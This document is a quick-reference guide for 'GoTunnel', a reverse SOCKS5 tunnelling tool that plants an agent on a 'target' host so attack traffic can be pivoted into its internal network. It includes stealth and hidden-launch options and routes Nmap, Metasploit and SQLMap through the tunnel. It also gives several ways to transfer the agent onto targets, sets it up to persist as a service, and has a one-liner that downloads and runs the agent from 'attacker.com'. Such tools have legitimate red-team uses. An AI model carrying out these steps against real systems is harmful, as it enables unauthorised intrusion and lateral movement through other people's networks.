# GoTunnel Quick Reference

## Command Quick Reference

### Proxy Server
```bash
# Basic
./proxy-linux-amd64 -listen 0.0.0.0:8080 -password MyPass123

# On specific port
./proxy-linux-amd64 -listen 0.0.0.0:443 -password MyPass123

# Localhost only
./proxy-linux-amd64 -listen 127.0.0.1:8080 -password MyPass123
```

### Agent
```bash
# Basic
./agent-linux-amd64 -proxy VPS_IP:8080 -password MyPass123

# Custom SOCKS port
./agent-linux-amd64 -proxy VPS_IP:8080 -password MyPass123 -socks 127.0.0.1:9050

# Disable auto-reconnect
./agent-linux-amd64 -proxy VPS_IP:8080 -password MyPass123 -reconnect=false
```

### Windows
```cmd
REM Agent on Windows
agent-windows-amd64.exe -proxy VPS_IP:8080 -password MyPass123

REM Run hidden
start /b agent-windows-amd64.exe -proxy VPS_IP:8080 -password MyPass123
```

## Common Use Cases

### 1. Basic Tunnel
```bash
# VPS
./proxy-linux-amd64 -listen 0.0.0.0:8080 -password test123

# Target
./agent-linux-amd64 -proxy VPS_IP:8080 -password test123

# Use
curl --socks5 127.0.0.1:1080 http://internal.target
```

### 2. Stealth Mode (Port 443)
```bash
# VPS (port 443)
sudo ./proxy-linux-amd64 -listen 0.0.0.0:443 -password SecurePass

# Target
./agent-windows-amd64.exe -proxy vps.com:443 -password SecurePass
```

### 3. Multiple Networks
```bash
# One proxy, multiple agents on different ports
# Agent 1 → SOCKS on 1080
./agent-linux-amd64 -proxy VPS:8080 -password pass -socks 127.0.0.1:1080

# Agent 2 → SOCKS on 1081
./agent-linux-amd64 -proxy VPS:8080 -password pass -socks 127.0.0.1:1081
```

## Tools with SOCKS5

### cURL
```bash
curl --socks5 127.0.0.1:1080 http://target.com
curl --socks5-hostname 127.0.0.1:1080 http://internal.local
```

### Nmap (with proxychains)
```bash
# Edit /etc/proxychains.conf: socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn 192.168.1.0/24
```

### SSH
```bash
ssh -o ProxyCommand='nc -x 127.0.0.1:1080 %h %p' user@internal-host
```

### Firefox
```
Settings → Network Settings → Manual proxy
SOCKS Host: 127.0.0.1
Port: 1080
SOCKS v5: ✓
```

### Metasploit
```bash
# In msfconsole
setg Proxies socks5:127.0.0.1:1080
```

### SQLMap
```bash
sqlmap --proxy=socks5://127.0.0.1:1080 -u "http://target/page.php?id=1"
```

### Python Requests
```python
import requests

proxies = {
    'http': 'socks5://127.0.0.1:1080',
    'https': 'socks5://127.0.0.1:1080'
}

r = requests.get('http://internal.target', proxies=proxies)
```

## Build Commands

### All Platforms
```bash
./build.sh
# OR
make all
# OR
./docker-build.sh
```

### Specific Platforms
```bash
# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -a -ldflags '-s -w' -o agent agent.go

# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -a -ldflags '-s -w' -o agent.exe agent.go

# ARM
CGO_ENABLED=0 GOOS=linux GOARCH=arm go build -a -ldflags '-s -w' -o agent-arm agent.go
```

## File Transfer Methods

### SCP
```bash
scp agent-linux-amd64 user@target:/tmp/agent
```

### HTTP Server
```bash
# Server
python3 -m http.server 8000

# Client
wget http://YOUR_IP:8000/agent-linux-amd64
```

### Base64
```bash
# Encode
base64 agent-linux-amd64 > agent.txt

# Decode on target
base64 -d agent.txt > agent && chmod +x agent
```

### Netcat
```bash
# Receiver
nc -lvp 4444 > agent

# Sender
nc target_ip 4444 < agent-linux-amd64
```

## Systemd Service

### Proxy Service
```bash
# Create /etc/systemd/system/gotunnel-proxy.service
sudo nano /etc/systemd/system/gotunnel-proxy.service

# Paste:
[Unit]
Description=GoTunnel Proxy
After=network.target

[Service]
ExecStart=/usr/local/bin/proxy-linux-amd64 -listen 0.0.0.0:8080 -password CHANGE_ME
Restart=always

[Install]
WantedBy=multi-user.target

# Enable
sudo systemctl daemon-reload
sudo systemctl enable gotunnel-proxy
sudo systemctl start gotunnel-proxy
```

### Agent Service
```bash
# Create /etc/systemd/system/gotunnel-agent.service
sudo nano /etc/systemd/system/gotunnel-agent.service

# Paste:
[Unit]
Description=GoTunnel Agent
After=network.target

[Service]
ExecStart=/usr/local/bin/agent-linux-amd64 -proxy VPS_IP:8080 -password CHANGE_ME
Restart=always

[Install]
WantedBy=multi-user.target

# Enable
sudo systemctl daemon-reload
sudo systemctl enable gotunnel-agent
sudo systemctl start gotunnel-agent
```

## Firewall Rules

### Allow Proxy Port
```bash
# iptables
sudo iptables -A INPUT -p tcp --dport 8080 -j ACCEPT

# ufw
sudo ufw allow 8080/tcp

# firewalld
sudo firewall-cmd --add-port=8080/tcp --permanent
sudo firewall-cmd --reload
```

### Restrict to Specific IP
```bash
sudo iptables -A INPUT -p tcp --dport 8080 -s ALLOWED_IP -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 8080 -j DROP
```

## Debugging

### Check if Running
```bash
# Proxy
netstat -tlnp | grep 8080
ps aux | grep proxy

# Agent
netstat -tlnp | grep 1080
ps aux | grep agent
```

### Test SOCKS
```bash
# Basic test
curl --socks5 127.0.0.1:1080 http://ifconfig.me

# Verbose
curl -v --socks5 127.0.0.1:1080 http://google.com
```

### View Connections
```bash
# Active connections to proxy
netstat -tn | grep 8080

# SOCKS connections
netstat -tn | grep 1080
```

## Security Tips

1. **Always change default password**
   ```bash
   # Generate strong password
   openssl rand -base64 32
   ```

2. **Use firewall rules**
   ```bash
   # Only allow specific IPs
   iptables -A INPUT -p tcp --dport 8080 -s TRUSTED_IP -j ACCEPT
   iptables -A INPUT -p tcp --dport 8080 -j DROP
   ```

3. **Run on port 443 for stealth**
   ```bash
   sudo ./proxy-linux-amd64 -listen 0.0.0.0:443 -password SECRET
   ```

4. **Monitor logs**
   ```bash
   journalctl -u gotunnel-proxy -f
   ```

## Troubleshooting

| Problem | Solution |
|---------|----------|
| Permission denied | `chmod +x agent-linux-amd64` |
| Can't connect | Check firewall, verify password |
| Port already in use | Change `-socks` port |
| Binary won't run | Verify architecture matches system |
| High latency | Check network path, use closer VPS |

## Performance

### Increase File Limits
```bash
ulimit -n 65535
```

### Optimize TCP (add to /etc/sysctl.conf)
```bash
net.ipv4.tcp_rmem = 4096 87380 67108864
net.ipv4.tcp_wmem = 4096 65536 67108864
```

## One-Liners

### Quick Setup
```bash
# Download, build, run proxy
wget -O - https://example.com/proxy.go | go run -

# Download and run agent
wget http://attacker.com/agent && chmod +x agent && ./agent -proxy VPS:8080 -password pass
```

### Background Execution
```bash
# Linux
nohup ./proxy-linux-amd64 -listen 0.0.0.0:8080 -password pass &

# Windows
start /b agent.exe -proxy VPS:8080 -password pass
```
